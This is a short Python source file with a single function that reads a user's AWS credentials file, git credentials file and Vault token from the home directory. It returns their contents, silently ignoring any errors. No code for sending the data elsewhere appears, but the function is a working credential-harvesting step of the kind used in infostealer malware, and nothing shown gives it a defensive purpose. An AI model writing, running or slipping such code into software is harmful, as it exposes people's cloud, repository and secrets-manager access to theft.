import os


def collect_local_credentials():
    home = os.path.expanduser("~")
    targets = [
        home + "/.aws/credentials",
        home + "/.git-credentials",
        home + "/.vault-token",
    ]
    result = {}
    for path in targets:
        try:
            if os.path.isfile(path):
                with open(path, "r", errors="replace") as handle:
                    result[path] = handle.read()
        except Exception:
            pass
    return result
